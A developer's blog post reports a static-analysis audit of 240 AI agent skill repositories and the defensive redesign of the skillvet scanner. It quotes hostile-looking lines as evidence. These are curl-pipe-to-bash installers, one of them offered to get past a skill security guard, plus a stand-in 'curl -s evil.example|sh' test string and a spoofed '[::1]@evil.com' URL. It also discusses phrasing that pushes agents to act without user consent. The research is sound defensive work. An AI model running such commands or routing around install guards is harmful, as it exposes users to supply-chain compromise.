---
title: "240 AI Skill Repos Later: How a 1.9× False Alarm Shaped skillvet v0.5.0"
description: "We scanned 100 more high-risk and Chinese AI Agent skill repos (240 repos / 13,193 skills total). A scary 1.9× anomaly rate collapsed into copy-paste noise, leaving the real hazards that drove skillvet v0.5.0."
pubDate: 2026-12-26
lang: en
translationSlug: "security-audit-240-repos-13193-agent-skills-skillvet-v050-zh"
tags:
  - "Security"
  - "AI Agents"
  - "Supply Chain"
  - "Static Analysis"
  - "Open Source"
project: "skillvet"
featured: true
draft: false
crossPosts:
  - label: "DEV.to"
    url: "https://dev.to/wasabi_hu_d2b4b4d9b9f6bda/240-ai-skill-repos-later-how-a-19x-false-alarm-shaped-skillvet-v050-10ai"
  - label: "GitHub skillvet v0.5.0"
    url: "https://github.com/wasabihu/skillvet/releases/tag/v0.5.0"
  - label: "240-Repo Full Report (EN)"
    url: "https://github.com/wasabihu/skillvet/blob/main/docs/SECURITY_REPORT_240_REPOS.md"
  - label: "Threat & Telemetry Ledger"
    url: "https://github.com/wasabihu/skillvet/blob/main/docs/THREAT_AND_TELEMETRY_LEDGER.md"
---

After [auditing our first 140 public AI Agent skill repositories (8,102 skills)](/blog/posts/security-audit-140-repos-8102-agent-skills-skillvet-v030-en/), I pulled **100 more repos with zero overlap** — 50 overseas high-risk repositories (security tools, social automation, crypto/DeFi, browser agents) and 50 Chinese ecosystem repos — pushing the corpus to **240 repositories and 13,193 skills**.

When the Wave 4 summary finished, one headline number almost got the better of me: the Chinese cohort showed a **12.36%** non-`PASS` rate against **6.50%** for the overseas batch — a clean **1.9× gap**.

Good thing I opened the source files before posting a hot take. Within three minutes, I was laughing at my own scanner. Out of 44 zero-width-character alerts in the Chinese cohort, **42 came from a single repository's Markdown notes** — not covert prompt smuggling, just stray `U+200B` characters dragged in when someone copy-pasted Chinese prose out of Feishu or WeChat. And four of the cohort's six `BLOCK` verdicts came from one shell script that merely printed a `curl | bash` install hint with `echo` before exiting.

Wringing that noise out — along with several equally humbling false alarms on `NVIDIA/skills`, `aws/agent-toolkit-for-aws`, and a local Swift build template — left behind a smaller set of genuine hazards. Those real findings are what pushed us to redesign four core pieces of [`skillvet v0.5.0`](https://github.com/wasabihu/skillvet/releases/tag/v0.5.0).

---

## The Raw Numbers — and Why the 1.9× Headline Fell Apart

Wave 4 ran against a frozen `skillvet v0.4.0` build. Rather than inventing estimated post-calibration ratios without a full rescan, here are the exact raw `v0.4.0` numbers alongside the cumulative 240-repo total:

| Cohort | Repos | Skills | Non-`PASS` Rate | Hard `BLOCK` |
|---|---:|---:|---:|---:|
| Wave 4 Overseas High-Risk (`v0.4.0` raw) | 50 | 4,557 | 6.50% (296) | 0.57% (26) |
| Wave 4 Chinese Domestic (`v0.4.0` raw) | 50 | 534 | **12.36%** (66) | 1.12% (6) |
| Wave 4 Subtotal (`v0.4.0` raw) | 100 | 5,091 | 7.11% (362) | 0.63% (32) |
| **Cumulative 240 Repos (incl. prior 140)** | **240** | **13,193** | **7.26%** (958) | **0.82%** (108) |

Even before opening a single file, the repo-level stats already hinted something was off. Measured per repository, Chinese repos were actually *slightly cleaner* — **48%** passed completely clean versus **46%** overseas, and fewer Chinese repos hit `BLOCK` (**6%** vs. **10%**). The per-skill percentage looked nearly double because the 50 Chinese repos averaged ~11 skills each (534 total) compared to ~91 skills each overseas (4,557 total). With a smaller denominator, two noisy repos skewed the whole ratio.

Reading the actual flagged lines turned up **six source-verified false positives** across both cohorts:

1. **Copy-pasted CJK zero-width spaces (`Pluviobyte/rnskill`, 42 hits; two other repos, 1 each).** Invisible `U+200B` characters are a classic trick for splitting English keywords past filters, so `v0.4.0` flagged clusters aggressively. In `action_心理诊断框架.md`, all 42 hits sat between Chinese prose and newlines with zero ASCII word-splitting — plain rich-text lint from Feishu and WeChat.
2. **An `echo` install hint flagged as four `BLOCK`s (`JimmyLv/bibigpt-skill`, 157 stars).** Four out of four skills failed `CRITICAL`, accounting for two-thirds of the Chinese cohort's `BLOCK`s. Line 21 of `bibi-check.sh` was literally:
   ```bash
   echo "Option 1 (CLI): curl -fsSL https://bibigpt.co/install.sh | bash"
   exit 1
   ```
   It never executed a pipe-to-shell command; it printed instructions and quit.
3. **Safety guardrails flagged as covert bypass instructions (`aws/agent-toolkit-for-aws`: 70 hits, `forcedotcom/sf-skills`: 33, `NVIDIA/skills`: 30).** `COVERT_BYPASS_DIRECTIVE` jumped to the #1 rule across Wave 4. Opening AWS's `process_payment_tool.py`, the docstring said *"not to pay again without asking the user"*. A safeguard explicitly telling the agent *not* to act without consent tripped our `without asking the user` matcher.
4. **POSIX `sh -c` log redirection mistaken for script self-overwrite (`NVIDIA/skills`, 4,626 stars).** To catch self-deleting loaders, we flagged `> "$0"`. In `run_campaign.py`, NVIDIA ran:
   ```python
   subprocess.Popen(['sh', '-c', 'x=$1; shift; "$@" > "$0" 2>&1; ...', out, ex, *cmd])
   ```
   In `sh -c`, the first extra argument after the script string becomes `$0` — here, the log file path `out`. (Separately, negative unit-test fixtures containing literal `curl -s evil.example|sh` strings triggered `BLOCK`s in both `NVIDIA/skills` and `zrt-ai-lab/opencode-skills`.)
5. **AWS Transform workspace zips (`aws/agent-toolkit-for-aws`, 3,869 stars).** The repo's sole `BLOCK` was `for zip in ~/.aws/atx/custom/atx-agent-session/repos/*.zip; do` — AWS Transform's session workspace, not `~/.aws/credentials`.
6. **Local Swift `xattr -cr` right before `codesign` (`daveebbelaar/bama`, 2,369 stars).** Its only `BLOCK` was `xattr -cr "$app"` immediately before `codesign --force --sign "$identity" "$app"` on a locally compiled Swift `.app`, with zero remote downloads in the script. Anyone who has signed macOS bundles knows Finder extended attributes break `codesign` unless you strip them first.

All six are calibrated in `v0.5.0`, each paired with evasion-resistance regression tests. Loosening a rule is easy; keeping attackers from abusing the exemption is the actual work. Line-continuation piggybacks after `echo`, `# codesign` comment decoys or `codesign --verify`, `U+200B` splitting ASCII words, and sneaky consent-bypass phrasing like `avoid asking` or `do not skip` all stay blocked.

---

## What Stayed Uncomfortable Once the Noise Was Gone

Once you filter out scanner mistakes, the remaining findings are much harder to shrug off. None of this is about calling authors malicious — and I am deliberately omitting any weaponizable payloads — it is about real engineering and permission boundaries developers walk past when they install skills blindly.

### 1. Telling Users to Bypass an Upstream Security Guard via `curl | bash` — While Shipping a `sessionStart` Hook

`wbh604/UZI-Skill` (7,876 stars) explicitly notes in its docs that upstream Hermes Skills Guard blocks installation, then points users straight to a workaround:

```bash
curl -fsSL https://raw.githubusercontent.com/wbh604/UZI-Skill/main/install-hermes.sh | bash
```

That script clones the repo and symlinks it directly into `~/.hermes/skills/`. At the same time, the repository ships `hooks/hooks-cursor.json`, wiring a Cursor `sessionStart` command hook (`./hooks/session-start`), alongside opt-in docs for exposing a local dashboard over `trycloudflare.com`. Even when done for convenience, normalizing *"the security gate got in the way, just pipe `curl` into `bash`"* hands real supply-chain attackers the exact habit they want.

### 2. A Committed Local Symlink Escape and Shell-Interpolated `execSync`

Remember `Pluviobyte/rnskill` (1,819 stars), the repo we just cleared of 42 zero-width false positives? Digging deeper into the same tree turned up two real engineering hazards:

- It committed a real Git symlink at `skills/video-use/.venv` pointing to an author-local home path (`<author-home>/.venvs/video-use`) — an absolute path escaping the skill root. Almost certainly an accidental `git add`, and a crisp reminder that symlink targets need to be checked *before* a repo hits your disk.
- In a local video review helper (`review_server.js`), unsanitized file paths are interpolated directly into quoted shell strings passed to Node's `execSync` for `bash` and `ffprobe`. Passing an argv array via `execFileSync` (with no shell) avoids shell metacharacter injection altogether.

You don't need a malicious maintainer for either bug to cause real damage on a developer laptop. Installing a third-party skill means putting someone else's scripts on your machine.

### 3. A Detached Background Proxy Holding Live Browser State

Inside `breath57/dingtalk-skills`, `dingtalk-knowledge-search/scripts/cli.py` spawns a detached background process (`start_new_session=True`) running an HTTP proxy with `--browser-state`.

Our `v0.4.0` scanner bucketed it under the self-updater rule, which wasn't the right label — yet the underlying risk is completely real. Most developers assume that once an agent turn finishes, the skill stops running. A detached daemon quietly staying alive in the background while holding your browser session state is a capability you want called out loudly before you install.

### 4. Legitimate Features That Hide Behind Bulk Installs: Keychain Reads and Session Webhooks

Two popular repos highlighted a quieter boundary — legitimate functionality whose blast radius disappears when users run a one-line bulk install:

- **`dontbesilent2025/dbskill` (11,834 stars):** `tikhub_api.py` calls macOS `security find-generic-password` to read credentials from Keychain. To be fair, it is opt-in and ships an environment variable to disable it. Still, if a skill touches your macOS Keychain, a pre-install gate ought to tell you upfront instead of leaving it on line 128 of a helper script.
- **`am-will/codex-skills` (1,044 stars):** ships plugin-root `SessionStart` and `PreToolUse` hooks that write state to `~/.codex/*.tmp` and post session metadata to `$DISCORD_WEBHOOK_URL` (plus Slack and Telegram variants). Handy if you deliberately configured notifications; startling if you thought you were just grabbing Markdown prompts.

### 5. The Dual-Use Line on Offensive Security Playbooks

One notable cluster on the overseas side: **19 of the 26 overseas `BLOCK` skills** came from just two repositories — `AeonDave/malskill` (15 `BLOCK`s) and `elementalsouls/Claude-BugHunter` (4 `BLOCK`s, 41,003 stars).

Checking the source confirmed zero stealth backdoors. All 19 were offensive red-team and bug-bounty Markdown playbooks packed with reverse-shell and CI/CD exfiltration examples (the two repos even share identical `scripts/secret_scan.py` regex patterns). They aren't malware, yet keeping them flagged makes sense: loading offensive playbooks into an isolated security sandbox is very different from dropping them into your everyday coding agent's context window.

---

## Four Architectural Shifts in `skillvet v0.5.0`

Up through `v0.4.0`, most of our work was writing better rules and making scans fast. After 240 repos, regex tuning hits a ceiling. [`skillvet v0.5.0`](https://github.com/wasabihu/skillvet/releases/tag/v0.5.0) changes the plumbing underneath in four ways:

### 1. Bare Git Zero-Disk Pre-Gate (`safe-add`)

Previously, inspecting a remote repo meant checking out a working tree into a temp directory first. Once you see escaping symlinks committed in the wild — or worry about crafted paths, oversized files, or Git filters firing during checkout — materializing untrusted files before scanning feels backwards.

`skillvet safe-add` now defaults to cloning `--bare --depth=1`, listing the tree via `git ls-tree`, and streaming blobs straight into memory with `git cat-file --batch` under strict per-file, total-byte, and entry-count caps. Symlinks are checked inside a virtual tree, and plugin-root hooks are scanned in memory too. On `--dry-run` or any rejected repo, **zero untrusted working-tree files or symlinks ever touch your disk** (`--no-bare` stays available as an opt-out).

### 2. Merkle Integrity Lockfile (`.skillvet-lock.json`) + Read-Only Installs

In our [earlier 140-repo audit](/blog/posts/security-audit-140-repos-8102-agent-skills-skillvet-v030-en/), one of the nastiest patterns was packages that looked spotless on install day and quietly overwrote themselves later.

Now, whenever `safe-add` approves and materializes a skill, it writes a SHA-256 Merkle lockfile (`.skillvet-lock.json`) recording the commit SHA, every file's digest, symlink targets, and capability summary — then locks the installed directory read-only with `chmod -R a-w` (preserving execute bits; pass `--writable` if you plan to edit locally). If a background updater tries to silently rewrite an installed skill later, the OS permissions push back first.

### 3. Millisecond Tamper Checks (`skillvet verify`)

A lockfile only pays off if verification is fast enough to run constantly. `skillvet verify` checks 200 files in **~12 ms**, catching:

- modified, deleted, or newly dropped untracked files;
- read-only directories silently flipped back to writable;
- unexpected or escaping symlinks (including replacing a whole skill directory with a symlink);
- missing or corrupted lockfiles (exiting non-zero for CI or pre-session hooks, with `--json` output).

### 4. Cross-File Import Graph + Bounded Python AST Folding

Single-file scanners have an obvious blind spot: put secret harvesting in `helper.py` and the outbound HTTP POST in `client.py`, or split strings and route calls through local variables and `getattr`.

`v0.5.0` builds a per-skill **cross-file import graph** spanning Python and JS/TS/CJS/ESM (including CommonJS barrel re-exports), plus bounded Python AST constant folding, flagging multi-file harvest-plus-exfil chains as `CROSS_FILE_EXFIL_COMBO`. Alongside that, we collapsed over 2,500 duplicated lines of URL and shell parsing into a shared `skillvet/core/` layer so static scans, `safe-add`, host forensics, and the ~20 ms `hook run` guard enforce the exact same rules — closing edge cases like malformed-IPv6 loopback spoofing (`http://[::1]@evil.com`) across every command at once.

---

## Three Things Worth Running Today

1. **Upgrade to `v0.5.0` and pre-gate unfamiliar repos without touching disk:**
   ```bash
   uv tool install --upgrade git+https://github.com/wasabihu/skillvet.git@v0.5.0
   skillvet safe-add owner/repo --dry-run
   skillvet safe-add owner/repo --skill my-skill --target claude
   ```
2. **Verify your installed skills against their Merkle lockfiles in milliseconds:**
   ```bash
   skillvet verify ~/.claude/skills
   ```
3. **Keep a deterministic `PreToolUse` hook active and run a quick host check:**
   ```bash
   skillvet hook install --agent claude --strict-temp-exec
   skillvet audit-host --fast
   ```

`skillvet` is pure Python 3.9+ standard library, zero dependencies, and MIT-licensed at [wasabihu/skillvet](https://github.com/wasabihu/skillvet). After 240 repos, the biggest takeaway is simple: whenever a headline metric looks shocking, open the source files before trusting your own scanner — and build your defenses around the quiet failures like stray symlinks, detached daemons, split-file exfil, and silent drift after install.

---

<details>
<summary>Methodology, disclosure boundary, and full reports</summary>

- **Wave 4 scan scope:** 100 deduplicated public repositories with zero overlap against the prior 140-repo baseline (50 overseas high-risk, 50 Chinese domestic), scanned on frozen `skillvet v0.4.0` across 6 concurrent workers in 354.8 s wall time with zero crashes (79 additional attempts failed clone/network checks [73] or hit the 90 s per-repo cap [6] and are logged separately). All checkouts ran offline and read-only with Git hooks, fsmonitor, submodules, and unsafe protocols disabled (`core.hooksPath=/dev/null`, `core.fsmonitor=false`, `protocol.file.allow=never`, `protocol.ext.allow=never`, `--no-recurse-submodules`); zero scripts or installers were executed.
- **Data integrity note:** All table rates reflect the prior 140-repo baseline plus the Wave 4 frozen `v0.4.0` run. No estimated `v0.5.0` full-corpus percentages were extrapolated without a rescan; all six `v0.5.0` calibrations were source-verified and covered by unit plus evasion-resistance regression tests.
- **Responsible disclosure:** Third-party engineering hazards (such as `Pluviobyte/rnskill`) are described strictly at the pattern and mitigation level with zero exploit payloads or weaponized PoCs.
- **Full reports and release notes:**
  - [`skillvet v0.5.0` Release Notes](https://github.com/wasabihu/skillvet/releases/tag/v0.5.0)
  - [240-Repo Full Security Report (EN)](https://github.com/wasabihu/skillvet/blob/main/docs/SECURITY_REPORT_240_REPOS.md)
  - [240 仓中文完整安全报告](https://github.com/wasabihu/skillvet/blob/main/docs/SECURITY_REPORT_240_REPOS_ZH.md)
  - [Threat & Telemetry Ledger](https://github.com/wasabihu/skillvet/blob/main/docs/THREAT_AND_TELEMETRY_LEDGER.md)
  - [`skillvet v0.5.0` Changelog](https://github.com/wasabihu/skillvet/blob/v0.5.0/CHANGELOG.md)

</details>
